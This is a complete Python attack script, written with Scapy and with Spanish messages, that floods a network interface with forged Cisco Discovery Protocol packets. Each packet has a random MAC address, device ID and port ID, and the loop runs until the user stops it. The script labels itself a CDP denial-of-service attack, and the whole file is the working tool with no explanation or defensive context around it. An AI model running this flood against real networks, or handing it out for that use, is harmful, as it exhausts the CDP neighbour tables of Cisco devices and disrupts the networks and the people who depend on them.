#!/usr/bin/env python3
from scapy.all import *
import time
import random

def cdp_flood(interface):
    print(f"[*] Iniciando ataque DoS CDP en la interfaz {interface}...")
    print("[*] Presiona Ctrl+C para detener el ataque.")
    
    load_contrib('cdp')
    
    try:
        while True:
            eth = Ether(dst="01:00:0c:cc:cc:cc", src=RandMAC())
            
            llc = LLC(dsap=0xaa, ssap=0xaa, ctrl=3)
            snap = SNAP(OUI=0x00000c, code=0x2000)
            
            # Generar cadenas aleatorias manualmente si RandString no está disponible
            random_device_id = ''.join(random.choices('ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789', k=10))
            random_iface_id = ''.join(random.choices('ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789', k=5))
            
            cdp = CDPv2_HDR(vers=2, ttl=180) / \
                  CDPMsgDeviceID(val=random_device_id) / \
                  CDPMsgPortID(iface=random_iface_id) / \
                  CDPMsgPlatform(val="Cisco IOS") / \
                  CDPMsgSoftwareVersion(val="Software malicioso DoS")
            
            pkt = eth / llc / snap / cdp
            sendp(pkt, iface=interface, verbose=0)
            
    except KeyboardInterrupt:
        print("\n[*] Ataque detenido por el usuario.")

if __name__ == "__main__":
    interfaz_atacante = "ens3" 
    cdp_flood(interfaz_atacante)